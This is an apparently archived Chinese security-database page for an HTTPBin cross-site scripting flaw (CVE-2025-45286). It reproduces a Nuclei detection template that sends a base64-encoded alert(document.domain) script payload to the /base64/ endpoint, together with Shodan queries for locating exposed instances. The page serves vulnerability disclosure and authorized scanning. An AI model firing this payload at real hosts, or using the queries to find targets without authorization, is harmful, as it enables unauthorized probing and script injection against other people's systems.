---
title: 'httpbin-xss: HTTPBin - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: HTTPBin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/httpbin/httpbin-xss.yaml
biupoc_url: https://poc.biu.life/ti/cBCTI2Q_IghccM69vGr7fkoVVtj_VjTq9KP-K8MOPIAfdkxrcVmBFR_6Hv6N4EYqY41SJRqt-tL3ccj5TPEFoz7eug
references:
- https://pentest-tools.com/vulnerabilities-exploits/httpbin-cross-site-scripting_26954
- https://nvd.nist.gov/vuln/detail/CVE-2025-45286
- https://security.snyk.io/vuln/SNYK-PYTHON-HTTPBIN-14723357
- https://github.com/postmanlabs/httpbin/issues/659
- https://www.sentinelone.com/vulnerability-database/cve-2025-45286/
- https://github.com/mccutchen/go-httpbin/security/advisories/GHSA-528q-4pgm-wvg2
- https://github.com/mccutchen/go-httpbin/issues/67
- https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMMCCUTCHENGOHTTPBINV2HTTPBIN-1932569
- https://s4e.io/tools/httpbin-content-type-reflection-xss-scanner
- https://s4e.io/tools/httpbin-base64-xss-scanner
---

# httpbin-xss: HTTPBin - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cBCTI2Q_IghccM69vGr7fkoVVtj_VjTq9KP-K8MOPIAfdkxrcVmBFR_6Hv6N4EYqY41SJRqt-tL3ccj5TPEFoz7eug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HTTPBin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HTTPBin contains a cross-site scripting vulnerability which can allow an attacker to execute arbitrary script. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: httpbin-xss

info:
  name: HTTPBin - Cross-Site Scripting
  author: Adam Crosser
  severity: high
  description: HTTPBin contains a cross-site scripting vulnerability which can allow an attacker to execute arbitrary script. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/postmanlabs/httpbin
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
    shodan-query:
      - html:"https://github.com/requests/httpbin"
      - title:"httpbin.org"
  tags: xss,httpbin,oss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/base64/PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '^<script>alert\(document.domain\)</script>$'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a00463044022043393b3255ad2849eb5aed18282d77ebee00e25e03cd7d4aa94e8ca58b085fd502201fa422fc1fefea115b8ebb996f2eb678e81517b0daee06c006097669fb3775ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_httpbin-xss-httpbin-cross-site-scripting.yaml`](../../pocs/2025/2025_httpbin-xss-httpbin-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/httpbin/httpbin-xss.yaml
- https://pentest-tools.com/vulnerabilities-exploits/httpbin-cross-site-scripting_26954
- https://nvd.nist.gov/vuln/detail/CVE-2025-45286
- https://security.snyk.io/vuln/SNYK-PYTHON-HTTPBIN-14723357
- https://github.com/postmanlabs/httpbin/issues/659
- https://www.sentinelone.com/vulnerability-database/cve-2025-45286/
- https://github.com/mccutchen/go-httpbin/security/advisories/GHSA-528q-4pgm-wvg2
- https://github.com/mccutchen/go-httpbin/issues/67
- https://security.snyk.io/vuln/SNYK-GOLANG-GITHUBCOMMCCUTCHENGOHTTPBINV2HTTPBIN-1932569
- https://s4e.io/tools/httpbin-content-type-reflection-xss-scanner
- https://s4e.io/tools/httpbin-base64-xss-scanner
